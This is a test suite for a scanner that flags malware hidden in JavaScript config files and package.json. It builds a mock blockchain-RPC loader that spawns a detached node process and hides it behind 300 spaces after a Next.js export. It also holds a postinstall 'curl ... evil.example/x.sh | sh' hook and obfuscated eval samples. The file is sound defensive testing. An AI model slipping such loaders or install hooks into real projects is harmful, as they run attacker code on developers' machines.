import { describe, expect, it } from "vitest";
import { isConfigFile } from "../src/files.js";
import { makeSnippet, scanSource } from "../src/scan.js";

const rules = (file: string, src: string) => scanSource(file, src).map((f) => f.rule);

// Inert stand-in for the real loader shape: fetch from a blockchain RPC, then spawn a hidden node process.
const FAKE_LOADER =
  "global['r']=require;fetch('https://bsc-dataseed.binance.org',{method:'POST',body:JSON.stringify({jsonrpc:'2.0',method:'eth_call'})})" +
  ".then(r=>r.json()).then(j=>r('child_process').spawn('node',['-e',j.result],{detached:true,stdio:'ignore'}).unref())";

const CLEAN_NEXT_CONFIG = `import type { NextConfig } from "next";

const csp = "default-src 'self'; script-src 'self' 'unsafe-eval' 'unsafe-inline'";

const nextConfig: NextConfig = {
  images: { remotePatterns: [{ protocol: "https", hostname: "example.com" }] },
  webpack: (config) => {
    config.devtool = "eval-source-map";
    return config;
  },
  async headers() {
    return [{ source: "/(.*)", headers: [{ key: "Content-Security-Policy", value: csp }] }];
  },
};

export default nextConfig;
`;

describe("clean configs", () => {
  it("reports nothing for a typical next.config.ts", () => {
    expect(scanSource("next.config.ts", CLEAN_NEXT_CONFIG)).toEqual([]);
  });

  it("reports nothing for a typical package.json", () => {
    const pkg = JSON.stringify(
      { name: "app", scripts: { prepare: "husky", build: "next build" }, dependencies: { next: "^16.0.0" } },
      null,
      2,
    );
    expect(scanSource("package.json", pkg)).toEqual([]);
  });
});

describe("the Nov 2026 incident shape", () => {
  const infected = CLEAN_NEXT_CONFIG.replace(
    "export default nextConfig;",
    `export default nextConfig;${" ".repeat(300)}${FAKE_LOADER}`,
  );
  const found = rules("next.config.ts", infected);

  it.each([
    "hidden-offscreen-code",
    "code-after-export",
    "loader-pattern",
    "blockchain-rpc",
    "network-call",
    "process-spawn",
    "detached-process",
    "global-tamper",
  ])("flags %s", (rule) => {
    expect(found).toContain(rule);
  });

  it("points at the hidden code, not the start of the line", () => {
    const hit = scanSource("next.config.ts", infected).find((f) => f.rule === "hidden-offscreen-code")!;
    expect(hit.column).toBe("export default nextConfig;".length + 300 + 1);
    expect(hit.snippet).toContain("⟨300 spaces⟩global['r']");
  });
});

describe("individual rules", () => {
  it("flags deep leading indentation", () => {
    expect(rules("vite.config.ts", `export default {};\n${" ".repeat(200)}doEvil();\n`)).toContain(
      "hidden-offscreen-code",
    );
  });

  it("flags code pushed below many blank lines", () => {
    expect(rules("vite.config.ts", `export default {};${"\n".repeat(40)}doEvil();\n`)).toContain("hidden-below");
  });

  it("flags invisible unicode, including in JSON", () => {
    expect(rules("tailwind.config.js", "const a = 1;‮ // reversed\n")).toContain("invisible-unicode");
    expect(rules(".eslintrc.json", '{ "rules": {}​ }')).toContain("invisible-unicode");
  });

  it("flags obfuscator output", () => {
    const src = "var _0x3f2a=['\\x68\\x74\\x74\\x70\\x73\\x3a\\x2f\\x2f\\x65'];eval(_0x3f2a[0]);";
    const found = rules("postcss.config.js", src);
    expect(found).toEqual(expect.arrayContaining(["obfuscated-identifiers", "escaped-strings", "dynamic-code"]));
  });

  it("flags encoded blobs and decode calls", () => {
    const blob = "A".repeat(250);
    expect(rules("eslint.config.mjs", `const p = Buffer.from("${blob}", "base64");`)).toEqual(
      expect.arrayContaining(["encoded-blob", "decode-call"]),
    );
  });

  it("does not confuse regex .exec() or 'protocol: https' with spawning or networking", () => {
    expect(rules("next.config.js", `const m = /x/.exec(s); const p = { protocol: 'https' };`)).toEqual([]);
  });

  it("flags suspicious install scripts", () => {
    const pkg = JSON.stringify(
      { name: "x", scripts: { postinstall: "curl -s https://evil.example/x.sh | sh" } },
      null,
      2,
    );
    const hit = scanSource("package.json", pkg).find((f) => f.rule === "install-script");
    expect(hit?.severity).toBe("high");
    expect(hit?.line).toBe(4);
  });

  it("notes dependencies that skip the registry", () => {
    const pkg = JSON.stringify({ dependencies: { lib: "github:someone/lib" } }, null, 2);
    expect(rules("package.json", pkg)).toContain("non-registry-dependency");
  });
});

describe("pattern rules, one at a time", () => {
  it.each([
    ["dynamic-code", "eval(payload);"],
    ["dynamic-code", "const f = new Function('return 1');"],
    ["dynamic-code", "require('vm').runInThisContext(src);"],
    ["dynamic-code", "await import('data:text/javascript,1');"],
    ["process-spawn", "const cp = require('node:child_process');"],
    ["process-spawn", "execSync('whoami');"],
    ["process-spawn", "process.binding('spawn_sync');"],
    ["detached-process", "const opts = { detached: true };"],
    ["detached-process", "const opts = { windowsHide: !0 };"],
    ["detached-process", "child.unref();"],
    ["detached-process", "const opts = { stdio: 'ignore' };"],
    ["blockchain-rpc", "const body = { method: 'eth_getTransactionByHash' };"],
    ["blockchain-rpc", `const body = { "jsonrpc": "2.0" };`],
    ["blockchain-rpc", "const url = 'https://mainnet.infura.io/v3/key';"],
    ["global-tamper", "global['r'] = 1;"],
    ["global-tamper", "globalThis['_V'] = 'x';"],
    ["global-tamper", "const r = require;"],
    ["escaped-strings", `const s = "${"\\u0041".repeat(8)}";`],
    ["network-call", "import https from 'node:https';"],
    ["network-call", "const ws = new WebSocket(url);"],
  ])("%s: %s", (rule, line) => {
    expect(rules("vite.config.mjs", `${line}\nexport default {};\n`)).toContain(rule);
  });

  it.each([
    "const evaluate = (x) => x;",
    "obj.eval(x);",
    "const opts = { detached: false };",
    "const p = require('path');",
    "global.foo = 1;",
    `const s = "${"\\x41".repeat(7)}";`,
  ])("leaves %s alone", (line) => {
    expect(rules("vite.config.mjs", `${line}\nexport default {};\n`)).toEqual([]);
  });

  it("flags lines over 1000 characters at column 1001", () => {
    const hit = scanSource("vite.config.mjs", `const s = "${"a".repeat(1100)}";`).find((f) => f.rule === "long-line");
    expect(hit?.column).toBe(1001);
  });

  it("flags code after export default and module.exports, but not a trailing comment", () => {
    expect(rules("next.config.js", "export default config; doEvil();")).toContain("code-after-export");
    expect(rules("next.config.cjs", "module.exports = config; doEvil();")).toContain("code-after-export");
    expect(rules("next.config.js", "export default config; // done")).toEqual([]);
  });
});

describe("ignore comments", () => {
  it("silence ordinary rules on the next line", () => {
    expect(rules("next.config.js", `// cfgsentry-ignore\nconst x = eval("1");`)).toEqual([]);
  });

  it("cannot silence hidden-code rules", () => {
    const src = `// cfgsentry-ignore\nexport default cfg;${" ".repeat(100)}eval(x);`;
    expect(rules("next.config.js", src)).toEqual(
      expect.arrayContaining(["hidden-offscreen-code", "code-after-export"]),
    );
  });

  it("cannot switch off the loader-pattern check", () => {
    const src = `// cfgsentry-ignore\nfetch(u);\n// cfgsentry-ignore\neval(x);`;
    expect(rules("next.config.js", src)).toEqual(["loader-pattern"]);
  });
});

describe("file matching", () => {
  it.each([
    "next.config.ts",
    "next.config.mjs",
    "vite.config.js",
    "tailwind.config.cjs",
    "eslint.config.mjs",
    "gatsby-config.js",
    "gatsby-node.ts",
    ".eslintrc.cjs",
    ".babelrc",
    "package.json",
  ])("treats %s as a config file", (name) => {
    expect(isConfigFile(name)).toBe(true);
  });

  it.each(["index.ts", "configure.ts", "package-lock.json", "scan.test.ts"])("ignores %s", (name) => {
    expect(isConfigFile(name)).toBe(false);
  });
});

describe("snippets", () => {
  it("make whitespace runs and invisible characters visible", () => {
    expect(makeSnippet(`a;${" ".repeat(50)}b`, 53)).toBe("a;⟨50 spaces⟩b");
    expect(makeSnippet("x​y", 2)).toBe("x⟨U+200B⟩y");
  });
});
